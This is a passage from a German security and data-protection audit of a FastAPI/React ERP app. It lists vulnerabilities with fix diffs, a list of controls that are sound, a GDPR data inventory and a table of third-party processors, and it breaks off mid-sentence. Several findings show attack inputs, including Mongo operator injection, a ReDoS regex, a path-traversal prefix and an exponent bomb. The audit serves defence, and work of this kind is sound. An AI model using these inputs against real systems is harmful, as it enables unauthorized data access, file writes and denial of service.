### #23 | hoch | Authentifizierung (Brute Force) | `backend/routes/auth.py:28,62-72`, `backend/models/user.py:61,70`, `deploy/Caddyfile`

**Problem:** Kein Rate-Limit (weder im Backend noch in Caddy), kein Lockout, keine
Passwortregel. Timing-Orakel: bcrypt läuft nur bei existierender E-Mail (~250 ms vs.
~1 ms). Registrierung meldet „Email already registered".

**Risiko:** Passwörter wie `a` sind erlaubt; Online-Brute-Force gegen bekannte
Mitarbeiter-Adressen ist unbegrenzt möglich.

**Fix:** `slowapi` (5 Versuche/Minute/IP auf `/auth/login`), Dummy-Hash bei unbekannter
E-Mail, Mindestlänge 12.

```diff
--- a/backend/routes/auth.py
+++ b/backend/routes/auth.py
+from slowapi import Limiter
+from slowapi.util import get_remote_address
+limiter = Limiter(key_func=get_remote_address)
+_DUMMY_HASH = hash_password("dummy-timing-equalizer")
 
 @router.post("/auth/login")
-async def login(user_data: UserLogin):
+@limiter.limit("5/minute")
+async def login(request: Request, user_data: UserLogin):
     db = get_db()
     user = await db.users.find_one({"email": user_data.email})
-    if not user or not verify_password(user_data.password, user["password_hash"]):
+    ok = verify_password(user_data.password, user["password_hash"] if user else _DUMMY_HASH)
+    if not user or not ok or user.get("is_active") is False:
         raise HTTPException(status_code=401, detail="Invalid credentials")
```

Caddy hinter einem Proxy: `X-Forwarded-For` beachten (`get_remote_address` liest
`request.client`; hinter Caddy uvicorn mit `--proxy-headers --forwarded-allow-ips=*`
starten, sonst limitiert man Caddys interne IP).

**Aufwand:** S

---

### #24 | mittel | Konfiguration (CORS) | `backend/server.py:93-99`

**Problem:** `allow_origins=["*"]` fest im Code; die in beiden Compose-Dateien gesetzte
`CORS_ORIGINS` wird nie gelesen. `allow_credentials=False` verhindert Cookie-CSRF, aber
Token liegen in `localStorage`, also kann jede fremde Seite mit gestohlenem Token die
API nutzen und XSS-Payloads von überall nachladen.

**Fix:**

```diff
--- a/backend/server.py
+++ b/backend/server.py
+_cors = [o.strip() for o in os.environ.get("CORS_ORIGINS", "").split(",") if o.strip()]
 app.add_middleware(
     CORSMiddleware,
-    allow_origins=["*"],
+    allow_origins=_cors or ["http://localhost:3000"],
     allow_credentials=False,
-    allow_methods=["*"],
-    allow_headers=["*"],
+    allow_methods=["GET", "POST", "PUT", "PATCH", "DELETE"],
+    allow_headers=["Authorization", "Content-Type"],
 )
```

Im Server-Stack `CORS_ORIGINS=https://<domain>` in `server.env` (Frontend und API
teilen sich den Origin, CORS ist dort eigentlich gar nicht nötig).

**Aufwand:** S

---

### #25 | mittel | Konfiguration (Security-Header) | `deploy/Caddyfile:17-21`, `frontend/nginx.conf`, `frontend/public/index.html:47-73`

**Problem:** Gesetzt: `X-Content-Type-Options`, `X-Frame-Options`, `Referrer-Policy`.
Fehlend: **HSTS** (Caddy setzt es nicht automatisch), **CSP**, `Permissions-Policy`.
`SITE_ADDRESS=:80` ist als Betriebsart dokumentiert (reines HTTP). Eine CSP scheitert
derzeit an den Inline-Scripts (Emergent-Badge-Remover, PostHog) und dem Google-Fonts-Import.

**Fix** (nach #19):

```diff
--- a/deploy/Caddyfile
+++ b/deploy/Caddyfile
 	header {
 		X-Content-Type-Options nosniff
 		X-Frame-Options SAMEORIGIN
 		Referrer-Policy strict-origin-when-cross-origin
+		Strict-Transport-Security "max-age=31536000; includeSubDomains"
+		Permissions-Policy "camera=(), microphone=(), geolocation=()"
+		Content-Security-Policy "default-src 'self'; img-src 'self' data: blob:; style-src 'self' 'unsafe-inline'; script-src 'self'; connect-src 'self'; frame-src 'self' blob:; object-src 'none'; base-uri 'self'; frame-ancestors 'self'"
+		-Server
 	}
```

`style-src 'unsafe-inline'` ist wegen Tailwind/Radix-Inline-Styles nötig; `frame-src
blob:` für die Eingangsrechnungs-Vorschau. Den Badge-Remover in `index.html:47-73`
löschen (Emergent-Altlast). Bei `:80` HSTS nicht setzen.

**Aufwand:** S

---

### #26 | mittel | Injection (Mongo-Operatoren) | `backend/routes/warehouse.py:332-347,394-398,735,800`, `backend/routes/invoices.py:1210`, `backend/routes/purchase.py:788`, 30+ Stellen mit `data: dict = Body(...)`

**Problem:** IDs aus `dict`-Bodies gehen ungeprüft in `find_one({"id": …})`.
`{"order_id": {"$gt": ""}}` trifft die erste beliebige Bestellung.

**Risiko:** Gering, weil IDs ohnehin lesbar sind, aber: Ist-Menge oder Nachbestellung
auf einem fremden Beleg per Operator statt per ID, und ein zukünftiger Filter nach
Owner wäre damit umgehbar.

**Fix:** Pydantic-Modelle für alle `dict`-Bodies (siehe #4). Kurzfristig eine
Hilfsfunktion `as_id(value) -> str`, die `isinstance(value, str)` und UUID-Format erzwingt,
an allen `find_one({"id": data[...]})`-Stellen.

**Aufwand:** M

---

### #27 | mittel | Injection (Regex / ReDoS) | `backend/routes/settings.py:268`, `backend/routes/sales.py:2296`, `backend/routes/purchase.py:532`, `backend/routes/helpers/numbering.py:107,117`, `backend/services/logistics_service.py:653`

**Problem:** `q` bzw. das Nummernkreis-Präfix landen ohne `re.escape` in `$regex`
(`sales.py:2660` macht es richtig).

**Risiko:** `?q=(a+)+$` erzeugt langsame Scans über fünf Felder; Präfix `.*` kippt die
Zähler-Erstbefüllung (`_max_suffix` matcht dann alle Belege).

**Fix:**

```diff
-    regex = {"$regex": q, "$options": "i"}
+    regex = {"$regex": re.escape(q), "$options": "i"}
```

und im Nummernkreis `re.escape(prefix)` plus Validierung `^[A-Z]{1,6}$` beim Speichern (#11).

**Aufwand:** S

---

### #28 | mittel | Path Traversal (Nummernkreis → Dateipfad) | `backend/routes/helpers/numbering.py:61-65`, `backend/services/pdf_service.py:1509-1511`, `backend/routes/sales.py:1759,2413,2489`, `backend/routes/purchase.py:2537`, `backend/routes/invoices.py:665`

**Problem:** Das Präfix aus den Geschäftsregeln wird ungeprüft in die Belegnummer und
diese in `Path(output_dir) / f"quote_{quote_number}.pdf"` übernommen. Nur
`einvoice_generator.py:373` ersetzt `/`. `/app` gehört `appuser` (Dockerfile:51).

**Risiko:** Präfix `../../app/routes/x` (bis #11 von jedem setzbar) → PDF wird nach
`/app/routes/…` geschrieben. Kein Code-Execution-Pfad (uvicorn lädt keine neuen Dateien
ohne Reload), aber Schreiben außerhalb des Zielordners.

**Fix:** Validierung beim Speichern (#11) und defensiv in `generate_pdf`:

```diff
     def generate_pdf(self, html_content: str, filename: str, output_dir: str = "/tmp/pdfs") -> str:
+        filename = re.sub(r"[^A-Za-z0-9._-]", "_", filename)
         Path(output_dir).mkdir(parents=True, exist_ok=True)
-        pdf_path = Path(output_dir) / filename
+        pdf_path = (Path(output_dir) / filename).resolve()
+        if pdf_path.parent != Path(output_dir).resolve():
+            raise ValueError("Ungültiger Dateiname")
```

**Aufwand:** S

---

### #29 | mittel | DoS (Formel-Evaluator) | `backend/utils/weight.py:27-34,41-61,100`

**Problem:** `ast.Pow` ohne Begrenzung; nur `ValueError/SyntaxError/ZeroDivisionError`
gefangen. Die Whitelist selbst ist korrekt (keine `Name`/`Call`/`Attribute`).

**Risiko:** Formel `breite**9**9**9` blockiert den einzigen uvicorn-Worker für alle
Nutzer; `10.0**400` → `OverflowError` → 500 bei jeder Gewichtsberechnung.

**Fix:**

```diff
--- a/backend/utils/weight.py
+++ b/backend/utils/weight.py
+_MAX_EXP = 16
+
+def _safe_pow(a, b):
+    if abs(b) > _MAX_EXP:
+        raise ValueError(f"Exponent > {_MAX_EXP} nicht erlaubt")
+    return operator.pow(a, b)
+
 _ALLOWED_BINOPS = {
     ...
-    ast.Pow: operator.pow,
+    ast.Pow: _safe_pow,
 ...
-    except (ValueError, SyntaxError, ZeroDivisionError):
+    except (ValueError, SyntaxError, ZeroDivisionError, OverflowError, RecursionError):
```

Plus Formel-Validierung beim Speichern der Geschäftsregeln (Testauswertung mit
Dummy-Werten, Längenlimit 200 Zeichen).

**Aufwand:** S

---

### #30 | mittel | Autorisierung (Ordner) | `backend/routes/sales.py:294,383,926,1190-1196`, `backend/routes/purchase.py:570`

**Problem:** Listen und Rename/Delete sind korrekt an `created_by` gebunden
(`_visible_folder_query`). Die **Zuordnung** eines Belegs zu einem Ordner prüft den
Besitzer aber nicht; jede Beleg-Liste liefert `folder_id` fremder Privatordner mit.
Admins können fremde Ordner nicht verwalten → verwaiste Ordner nach Austritt.

**Fix:** Beim Setzen von `folder_id` dieselbe `_visible_folder_query` anwenden und
404 werfen, wenn der Ordner für den Nutzer nicht sichtbar ist; Admin-Override in
Rename/Delete.

**Aufwand:** S

---

### #31 | mittel | Korrektheit (Skonto) | `backend/routes/invoices.py:1240,1271-1272`

**Problem:** `skonto_amount` wird je Zahlung auf den **vollen** Bruttobetrag berechnet und
für jede Zahlung mit `skonto_applied` aufsummiert.

**Risiko:** Zwei Teilzahlungen mit Skonto → Skonto doppelt in `paid_amount`; Rechnung
gilt als überzahlt oder bezahlt, obwohl Geld fehlt.

**Fix:** Skonto nur auf die Zahlung selbst (`payment_amount / (1 - rate)`), oder nur
einmal je Rechnung erlauben (Flag am Beleg statt an der Zahlung).

**Aufwand:** S

---

### #32 | mittel | Korrektheit (Insert-then-Update) | `backend/routes/invoices.py:1072-1083` (Storno), `backend/routes/invoices.py:1447-1458` (Schlussrechnung), `backend/routes/purchase.py:684-744` (Bestellt → AB), `backend/routes/purchase.py:928-973` (quick-create)

**Problem:** Neuer Beleg wird eingefügt, danach das Original aktualisiert, ohne
Kompensation. In `purchase.py` läuft die AB-Erzeugung nach dem Status-Write.

**Risiko:** Storno eingefügt, Update auf `storniert` scheitert → Original offen, Storno
existiert, zweiter Klick erzeugt zweiten Storno. Bestellung auf `ordered` ohne AB (der
Fall, den §5.5d nur für die Angebots-Vorbedingung behoben hat).

**Fix:** Reihenfolge umkehren (erst Original mit Filter auf alten Status markieren,
dann einfügen; bei Insert-Fehler Markierung zurücknehmen) oder Transaktionen (#6).

**Aufwand:** S je Stelle

---

### #33 | mittel | Korrektheit (verschluckte Fehler) | `backend/routes/warehouse.py:1165-1175`, `backend/routes/invoices.py:139-141`, `backend/routes/customers.py:140-142`, `backend/routes/suppliers.py:75-77`, `backend/routes/settings.py:659-664`

**Problem:** Auto-Rechnung bei `picked_up`: jede Exception nur `logging.error`, Antwort
`success: true` ohne `invoice_id`. Listen überspringen Dokumente mit Pydantic-Fehler
per `print` + `continue`. `reset-database` ignoriert `delete_many`-Fehler.

**Risiko:** Fracht auf „abgeholt", keine Rechnung, keine Meldung. Eine Rechnung mit
Legacy-Wert verschwindet stumm aus der Liste, obwohl DATEV sie exportiert hat (der
DATEV-Pfad liest roh).

**Fix:** Auto-Rechnung: Fehler in der Antwort als `invoice_error` zurückgeben und im
UI anzeigen. Listen: fehlerhafte Dokumente als `{"id": …, "_invalid": true}` mitliefern
statt verschweigen, `print` → `logger.warning`.

**Aufwand:** S

---

### #34 | mittel | DSGVO / Hygiene (PDF-Reste) | `backend/services/pdf_service.py:1507-1512`, `backend/routes/helpers/responses.py:32`, `backend/einvoice_generator.py:369`, `docker-compose.server.yml:69,145`

**Problem:** Jede PDF-Erzeugung schreibt nach `/tmp/pdfs|quotes|…`, `inline_pdf` hat
keinen `BackgroundTask` zum Löschen; E-Rechnungen liegen unter `/tmp/einvoices` im
**persistenten** Volume `pdf_temp`.

**Risiko:** Rechnungs-PDFs mit Adressen sammeln sich dauerhaft an, überleben Neustarts,
fehlen in jeder Löschkaskade und in keinem Backup-Konzept.

**Fix:** `generate_pdf_bytes` + `Response(content=…, media_type="application/pdf")`
statt Datei, oder `FileResponse(..., background=BackgroundTask(os.remove, path))`;
`pdf_temp`-Volume entfernen.

**Aufwand:** S

---

### #35 | mittel | DSGVO (Datenminimierung, Denormalisierung) | `backend/routes/helpers/audit.py:40`, `backend/routes/invoices.py:2252`, `backend/routes/warehouse.py:1398`, `backend/routes/purchase.py:1485,1536`, `backend/routes/samples.py:430,519`, `backend/routes/customer_files.py:82`, `backend/routes/helpers/attachments.py:181`, `frontend/src/App.js:101-102`

**Problem:** Mitarbeiter-E-Mail statt UUID in Audit-Log, Eingangsrechnungen,
Rechnungen (Warenausgang), Bestellungen, Musterbewegungen. `getattr(current_user,
"full_name", None)` existiert nicht am Modell → `uploaded_by_name` speichert faktisch
die E-Mail. `localStorage.user` enthält den kompletten User inkl. `email`, `created_at`.
`customers.sales_representative` (Freitext-Personenname) wird im Backend nirgends
verwendet.

**Fix:** Überall `current_user.id` speichern, Anzeige per Join (wie `customer_files`
mit `uploaded_by`); `full_name`-Property am `User`-Modell ergänzen; im Frontend nur
`id`, `role`, `first_name`, `last_name`, `permissions` ablegen.

**Aufwand:** M

---

### #36 | mittel | Korrektheit (Frontend Auth) | `frontend/src/App.js:59-69,89-98`, `frontend/src/utils/apiClient.js:9-17`

**Problem:** Zwei axios-Instanzen mit identischem Request-Interceptor, kein
Response-Interceptor. Nach Token-Ablauf (24 h) bleibt der Nutzer in einer „eingeloggten"
Shell, in der jede Aktion still scheitert (Dropdowns leer, Speichern ohne Fehlermeldung
bei leeren `catch`-Blöcken, siehe #38).

**Fix:**

```diff
--- a/frontend/src/utils/apiClient.js
+++ b/frontend/src/utils/apiClient.js
+apiClient.interceptors.response.use(
+  (res) => res,
+  (err) => {
+    if (err.response?.status === 401) {
+      localStorage.removeItem('token');
+      localStorage.removeItem('user');
+      if (!window.location.pathname.startsWith('/login')) window.location.assign('/login?expired=1');
+    }
+    return Promise.reject(err);
+  }
+);
```

Und `App.js` auf diese Instanz umstellen (Duplikat entfernen).

**Aufwand:** S

---

### #37 | mittel | DSGVO / Betrieb (Backups) | `deploy/README-Server.md:281-289,381-385,413-414`

**Problem:** Backup = manuelles `mongodump --gzip` ins Home-Verzeichnis, unverschlüsselt,
ohne Rotation, ohne Off-Site; die Anleitung markiert das selbst als offen. Uploads-Volumes
sind nicht Teil des Backups.

**Fix:** Cron auf dem Host: `mongodump` + `tar` der Volumes `incoming_invoices`,
`freight_docs` → `age`- oder `gpg`-verschlüsselt → Off-Site (z. B. Hetzner Storage Box),
Retention 30 Tage, Restore einmal geprobt und dokumentiert.

**Aufwand:** M

---

### #38 | mittel | Korrektheit (Frontend, Lost Update) | `frontend/src/components/sales/salesinquiry/useSalesInquiries.js:165`, leere `catch`-Blöcke in `useArticleDetail.js:55-61`, `WarenEingangTab.js:195,200`, `CustomerSettingsSection.js:57`, `ProductionPlanPage.js:62,67`, `useSamples.js:38`, `PaymentHistoryModal.js:23`, `usePurchaseInquiries.js:220`

**Problem:** Die Ordner-Zuweisung schickt das komplette lokal gecachte Anfrage-Objekt
als PUT und schluckt Fehler. Mehrere Ladefunktionen haben leere `catch`.

**Risiko:** Kollege hat die Anfrage inzwischen geändert → der Ordner-Klick überschreibt
dessen Positionen mit dem alten Stand, ohne Meldung.

**Fix:** `PATCH`-artiger Endpunkt nur für `folder_id` (oder PUT mit `{folder_id}` und
Whitelist aus #4); leere `catch` durch `toast.error` ersetzen.

**Aufwand:** S

---

### #39 | mittel | DSGVO (Auskunft) | keine Fundstelle (Funktion fehlt)

**Problem:** Kein Endpunkt, der alle Daten einer Person exportiert. Vorhanden sind nur
Teilansichten je Kunde und die DATEV-Debitorenliste (alle Kunden inkl. `email_invoices`).

**Fix:** siehe #18 Punkt 4.

**Aufwand:** M

---

### #40 | mittel | Konfiguration (Index-Fehler nur geloggt) | `backend/server.py:116-130`

**Problem:** Der Unique-Index auf `number_counters.key` ist der einzige Schutz der
Zähler-Erstbefüllung; sein Anlegen wird bei Fehler nur geloggt.

**Risiko:** Fehlt der Index (z. B. Dubletten im Altbestand), erzeugen zwei gleichzeitige
Erstzugriffe zwei Zähler-Dokumente → doppelte Belegnummern.

**Fix:** Für `number_counter_key` den Start abbrechen (`raise`), nur
`stock_article_key` darf weich scheitern.

**Aufwand:** S

---

### #41 | niedrig | Korrektheit (Übersichten gekappt) | `backend/routes/sales.py:329,849,1133`, `backend/routes/purchase.py:407,502`, `backend/routes/invoices.py:106,257,318-328`, `backend/routes/logistics.py:159,169,706,943`

**Problem:** `to_list(1000)` ohne Pagination; bei ~1.000 Belegen/Jahr verschwinden die
ältesten aus den Listen. Kundenguthaben summiert nur die ersten 1.000 Gutschriften.
DATEV ist korrekt (Cursor ohne Limit).

**Fix:** Pagination + Jahresfilter in den Übersichten (bereits als P3 im Backlog).

**Aufwand:** M

---

### #42 | niedrig | Korrektheit (Nummer vor Validierung) | `backend/routes/sales.py:670-673`, `backend/routes/invoices.py:39,61`

**Problem:** ANG- und PRJ-Nummer werden vor der Vorabvalidierung gezogen; ein 422
hinterlässt Lücken. Laut §5.3 sind Lücken akzeptiert, aber hier vermeidbar.

**Fix:** Validierung vor `generate_*_number()`.

**Aufwand:** S

---

### #43 | niedrig | Korrektheit (Null-Handling) | `backend/routes/invoices.py:240,1411,1143,1168,1250`

**Problem:** `original_invoice["customer_id"]`, `vorkasse_invoice["customer_id"]`,
`it.get("quantity", 0) / 1000` → KeyError/TypeError → 500 bei Rechnungen ohne Kunde
oder Positionen mit `quantity: null`.

**Fix:** `.get()` mit 400-Fehler, `quantity or 0`.

**Aufwand:** S

---

### #44 | niedrig | Betrieb (Worker-Referenz) | `backend/server.py:134`

**Problem:** `asyncio.create_task(...)` ohne gehaltene Referenz; laut CPython-Doku kann
der Task per GC verschwinden, der Worker stürbe still.

**Fix:** `app.state.scheduler_task = asyncio.create_task(...)`.

**Aufwand:** S

---

### #45 | niedrig | HTTP-Header (Content-Disposition) | `backend/routes/customer_files.py:151-157`

**Problem:** Header wird per Hand gebaut; ein Dateiname mit `"` (Upload erlaubt beliebige
Namen, nur die Endung wird geprüft) erzeugt einen kaputten Header. `logistics.py:893` und
`invoices.py:2365` nutzen korrekt `FileResponse(filename=)`.

**Fix:** `from starlette.responses import FileResponse`-Muster oder
`urllib.parse.quote` + `filename*=UTF-8''…`.

**Aufwand:** S

---

### #46 | niedrig | Fehlermeldungen | `backend/services/email_service.py:114-115`, `backend/routes/logistics.py:95,101,116-121`

**Problem:** `str(e)` von Resend geht bis in den Client; die Webhook-URL (Credential)
und Antwort-Bodies von Make.com landen im Log.

**Fix:** Generische Meldung an den Client, Details nur ins Log; Webhook-URL im Log maskieren.

**Aufwand:** S

---

### #47 | niedrig | Konfiguration (Reset löscht falsche Collection) | `backend/routes/settings.py:667`

**Problem:** Reset leert `db.counters`; die Nummernvergabe nutzt `number_counters`. Keine
Dublette, aber die Zähler laufen nach einem Reset weiter (Kommentar „start fresh" ist falsch).

**Fix:** `number_counters` löschen — aber nur, wenn wirklich alle Belege gelöscht wurden.

**Aufwand:** S

---

### #48 | niedrig | DSGVO (unbenutztes Feld) | `backend/models/customer.py:41`, `backend/routes/customers.py:112`

**Problem:** `sales_representative` (Freitext-Personenname) wird im Backend nur beim
Reset genullt, sonst nirgends verwendet.

**Fix:** Entfernen oder auf `user_id` des Vertreters umstellen.

**Aufwand:** S

---

## B) Sicherheits-Checkliste — was in Ordnung ist

| Bereich | Befund | Fundstelle |
|---|---|---|
| Passwort-Hashing | bcrypt, Cost 12, `checkpw` konstantzeitig | `backend/routes/helpers/auth.py:35-42` |
| JWT | HS256 fest, `exp` gesetzt, Secret ohne Fallback (Start bricht ab) | `helpers/auth.py:17-32` |
| JWT-Payload | nur `sub` + `exp`, Rolle wird je Request aus der DB gelesen | `auth.py:71`, `helpers/auth.py:68` |
| Passwort-Hash-Leak | `User(**user)` strippt `password_hash`; keine andere Stelle liest `db.users` | `auth.py:72,88,102` |
| Operator-Injection Login | `EmailStr` erzwingt String | `models/user.py:69` |
| `eval`/`exec`/`subprocess`/`pickle`/`yaml.load` | nicht vorhanden | Backend gesamt |
| Formel-Evaluator | AST-Whitelist ohne `Name`/`Call`/`Attribute`/`Subscript` | `utils/weight.py:47-59` |
| SSRF über Nutzer-URLs | ausgehende URLs kommen nur aus Env/Konstanten | `helpers/logistics.py:14-19` |
| ZUGFeRD-XML | lxml-Baum, kein String-Concat, kein Fremd-XML geparst | `einvoice_generator.py` |
| Upload-Speicherort | UUID-Dateinamen, kein `StaticFiles`, kein Caddy `file_server` | `invoices.py:2222-2225`, `Caddyfile:27-41` |
| Path Traversal Download | Pfad aus DB-Datensatz, nicht aus Request | `invoices.py:2365`, `logistics.py:893` |
| `customer_files` | Endungs-Whitelist + 10-MB-Limit | `utils/attachments.py:19-26`, `customer_files.py:58-71` |
| DOM-XSS | alle drei `dangerouslySetInnerHTML`/`srcDoc` mit DOMPurify, Preview-iframe mit `sandbox` | `DeviationEmailModal.js:172`, `PurchaseInquiryEmailModal.js:529`, `EmailPreviewPanel.jsx:71-74` |
| `href` mit Nutzerdaten | nur `mailto:`/`tel:` mit festem Schema | `CustomersPage.js:313,321` |
| Open Redirect | `serverUrl` prefixt immer `/api`, Pfade sind Konstanten + IDs | `downloadFile.js:25-33` |
| Fehlerseiten | kein globaler Handler, FastAPI-Standard „Internal Server Error" ohne Trace; `detail=f"…{exc}"` nur bei 400/422 mit Pydantic-Feldnamen | `logistics.py:562`, `sales.py:673,824` |
| `/docs`, `/openapi.json` | liegen am App-Root, Caddy leitet nur `/api/*` ans Backend → auf dem Server nicht erreichbar | `Caddyfile:27,39` |
| Server-Stack | Mongo ohne Port, Secrets als Pflicht-Variablen, Log-Rotation, `appuser` im Container, kein `--reload` | `docker-compose.server.yml`, `backend/Dockerfile:50-52` |
| Cookies | keine; kein `document.cookie` | Frontend gesamt |
| Nummernkreis | `find_one_and_update` + `$inc`, Unique-Index, Erstbefüllung mit `DuplicateKeyError`-Fallback | `helpers/numbering.py:137-155` |
| Background-Worker | ein Prozess (`--workers 1`), sequenziell, Exceptions gefangen | `server.py:137-150` |
| Ordner-Sichtbarkeit | LIST/Rename/Delete korrekt an `created_by` gebunden | `sales.py:425-526`, `purchase.py:249-352` |
| Firmendaten (IBAN) | `PUT /company-settings` Admin-only und Pydantic-typisiert | `settings.py:45-49` |
| Lager-Kunde | `is_internal_warehouse` über API nicht setzbar, nicht löschbar | `customers.py:35-54,186-192` |
| Logging | keine Passwörter, Tokens oder Request-Bodies im Anwendungslog | Backend gesamt |

---

## C) DSGVO / Datenschutz auf Code-Ebene

### C.1 Inventar personenbezogener Daten

| Datenfeld | Wo gespeichert | Wofür | Wie lange (Ist) |
|---|---|---|---|
| Mitarbeiter: `email`, `first_name`, `last_name`, `password_hash`, `role`, `permissions`, `created_at` | `users` (`models/user.py:73-81`) | Login, Rechte | unbegrenzt; Hard-Delete nur `users` |
| Mitarbeiter-E-Mail denormalisiert | `purchase_orders.audit_log[].user_email`, `order_confirmations.audit_log`, `incoming_invoices.uploaded_by`, `invoices.created_by` (Warenausgang), `purchase_orders.created_by`, `sample_movements.created_by_email`, `customer_files.uploaded_by_name`, `decorated_articles.created_by_name` | Anzeige „wer hat" | unbegrenzt, überlebt Nutzerlöschung |
| Mitarbeiter im Browser | `localStorage.user` (kompletter User) | Session | bis Logout |
| Kunde: `first_name`, `last_name`, `company`, `email_order_confirmation`, `email_invoices`, `vat_id`, `notes`, `sales_representative`, `datev_debitor_account` | `customers` (`models/customer.py:13-68`) | Stammdaten, Rechnung | unbegrenzt |
| Kunde denormalisiert: `customer_name`, `contact_person`, `delivery_address_name`, Adresse | alle Belege (`sales_inquiries`, `sales_quotes`, `order_confirmations`, `purchase_orders`, `production_plan`, `invoices`, `credit_notes`, `dunning_processes`, `packing_items`, `delivery_notes`, `registered_freight`, `decorated_articles`, `sample_*`), PDF, ZUGFeRD-XML, DATEV-Debitorenliste | Beleg | unbegrenzt (Rechnungen: 10 Jahre Pflicht) |
| Kunden-/Lieferanten-Ansprechpartner: `first_name`, `last_name`, `function`, `email`, `phone`, `mobile`, `notes` | `customers.contacts[]`, `suppliers.contacts[]` (`models/common.py:45-54`) | Kommunikation | mit Stammsatz |
| Adressen inkl. `name` (Ansprechpartner) | `customers.billing_address`, `delivery_addresses[]` | Versand, Rechnung | mit Stammsatz + auf Belegen |
| Lieferant: `name`, `email_*`, `contacts[]`, `notes`, `vat_id` | `suppliers` (`models/supplier.py:13-58`) | Einkauf | unbegrenzt |
| Provisionspartner: `name`, `company`, Adresse, `vat_id`, `email`, `phone`, Sätze (keine IBAN) | `commission_partners` (`models/invoice.py:397-412`) | Provisionsabrechnung | unbegrenzt; `commissions` verwaisen |
| CRM-Historie: `user_id`, `subject`, `description` (Freitext über Personen) | `customer_history` (`models/customer.py:125-132`) | Kundenkontakt | unbegrenzt, nicht bei Kundenlöschung |
| Druckdaten: `file_data` (Base64), `uploaded_by`, `uploaded_by_name` | `customer_files` | Produktion | unbegrenzt, nicht bei Kundenlöschung |
| Eingangsrechnungen (PDF mit Namen/Durchwahlen von Lieferantenmitarbeitern), `uploaded_by` | Volume `incoming_invoices`, `incoming_invoices` | Buchhaltung | bis Löschung des Belegs |
| Frachtdokumente | Volume `freight_docs`, `registered_freight` | Logistik | bis Löschung |
| Erzeugte PDFs (alle Belege) | `/tmp/*` im Container, `/tmp/einvoices` im **persistenten** Volume | Anzeige | nie gelöscht |
| Firma: `managing_director`, `phone`, `email`, `iban`, `bic`, `tax_number` | `company_settings` | Briefkopf | unbegrenzt (bewusst) |
| Übersetzte Anfragen mit Notizen | `inquiry_translations` | Fremdsprache | unbegrenzt |
| Access-Log: URL mit `?token=` (JWT mit User-UUID), Kunden-UUIDs in Pfaden, IP | Docker-json-file `wawi_backend` | — | 5 × 10 MB Rotation |
| Versendete Mails: Empfänger, Betreff, Anhangsnamen, Absender-ID | `sent_emails` (seit #7); der **Inhalt** weiter nur bei Resend | Nachvollziehbarkeit des Versands | unbegrenzt — **noch keine Löschfrist festgelegt** |

### C.2 Datenminimierung

- Mitarbeiter-E-Mail statt UUID an acht Stellen (#35); `uploaded_by_name` speichert
  wegen fehlendem `full_name` faktisch die E-Mail.
- `localStorage.user` enthält `email` und `created_at`, gelesen werden nur `id`,
  `role`, `permissions`, Name.
- `customers.sales_representative` ohne Verwendung (#48).
- Logging ist sparsam: keine Namen/Adressen im Anwendungslog. Ausnahme: uvicorn-Access-Log
  mit Token (#9) und Make.com-Antworten (#46, nur Tarife).

### C.3 Löschkonzept

Nicht vorhanden. Details und Konzept in **#18**. Kurz: alle Löschungen sind
`delete_one` auf eine Collection, keine Kaskade, keine Anonymisierung, keine TTL-Indizes,
kein Cleanup für Audit-Logs, Historie, Übersetzungen, PDFs im Volume oder Uploads.
`reset-database` löscht wahlweise alles inklusive aufbewahrungspflichtiger Rechnungen.

### C.4 Betroffenenrechte

- **Auskunft (Art. 15):** kein Export je Person (#39).
- **Löschung (Art. 17):** technisch nicht erfüllbar ohne Klarnamen auf Belegen zu lassen (#18).
- **Berichtigung (Art. 16):** Stammsatz änderbar; Belege behalten alte Werte (fachlich richtig).

### C.5 Verschlüsselung und Zugriff

- **Transit:** Caddy mit Let's Encrypt, wenn `SITE_ADDRESS` eine Domain ist; `:80` ist als
  reines HTTP dokumentiert (`Caddyfile:5-6`). Kein HSTS (#25). Intern Compose-Netz ohne TLS (üblich).
- **At Rest:** MongoDB Community ohne Verschlüsselung; Volumes auf Host-Disk. Base64-Dateien
  in der DB werden in jedem Dump vervielfacht.
- **Backups:** manuell, unverschlüsselt, im Home-Verzeichnis (#37).
- **DB-Zugriff:** Server-Stack ohne veröffentlichten Port ✓; Dev-Stack öffentlich mit
  Repo-Passwort (#21).
- **Anwendungszugriff:** jeder Eingeloggte liest alle Kunden/Kontakte (#3).

### C.6 Drittanbieter / Auftragsverarbeiter

| Dienst | Domain(s) | Sitz | Wann | Übermittelte Daten | Fundstelle |
|---|---|---|---|---|---|
| **PostHog** | `us.i.posthog.com`, `*-assets.i.posthog.com` | US | jeder Seitenaufruf, **vor Login, ohne Consent** | Besucher-ID (Cookie/localStorage), IP, User-Agent, `$current_url` mit Kunden-UUIDs, Klick-Elementtexte (Autocapture, können Namen enthalten). Kein `identify()` → keine E-Mail-Profile | `frontend/public/index.html:85-151` |
| **Google Fonts** | `fonts.googleapis.com`, `fonts.gstatic.com` | US | jeder Seitenaufruf, vor Login | IP-Adresse | `frontend/src/App.css:2` |
| **Resend** | API `api.resend.com` (Backend) | US (EU-Region nur per Kontoeinstellung, im Code nicht gesetzt) | bei jedem Versand | Empfänger, Betreff, HTML mit Kundenname/Anrede/Positionen, Beleg-PDF (Adresse, Ansprechpartner, Firmen-IBAN), Druckdaten, Anhänge | `backend/services/email_service.py:91-106` |
| **Make.com** Transport | `hook.eu2.make.com` (Backend) | EU | automatisch bei Angebot aus Einkaufsanfrage, manuell | PLZ (2-stellig auto / voll manuell), Gewichte, Warenwert, Positionsnummern; **keine** Namen | `backend/routes/logistics.py:79-122`, `purchase.py:2464-2473` |
| **Make.com** Preiskalkulation | `hook.eu2.make.com` (**direkt aus dem Browser**) | EU | manuell im Kalkulationsmodal | Produktspezifikation, Browser-IP des Mitarbeiters | `frontend/src/components/purchase/inquiry/calcUtils.js:257` |
| **Let's Encrypt** | ACME | US (ISRG) | Zertifikat | Domainname (öffentlich in CT-Logs) | `deploy/Caddyfile:4` |

Vom Frontend kontaktierte Domains (vollständig): eigener Origin (`/api`),
`us.i.posthog.com`, `*-assets.i.posthog.com`, `fonts.googleapis.com`, `fonts.gstatic.com`,
`hook.eu2.make.com`. Links (nicht geladen): `ec.europa.eu` (Impressum).

### C.7 Cookies / Consent

Die App setzt selbst keine Cookies. PostHog setzt beim Laden eine Besucher-ID
(Cookie oder localStorage), **vor** jeder Einwilligung; es gibt kein Consent-Banner.
Nach Entfernen von PostHog und lokalem Font-Bundling ist kein Consent-Banner nötig
(nur technisch notwendige Speicherung: `localStorage.token`).

---

## D) Abhängigkeiten (CVE-Prüfung)

**Methode:** Alle 96 Pins aus `backend/requirements.txt` gegen `api.osv.dev` (dieselbe
Datenquelle wie `pip-audit`; `pip-audit` selbst scheiterte unter Windows an einem
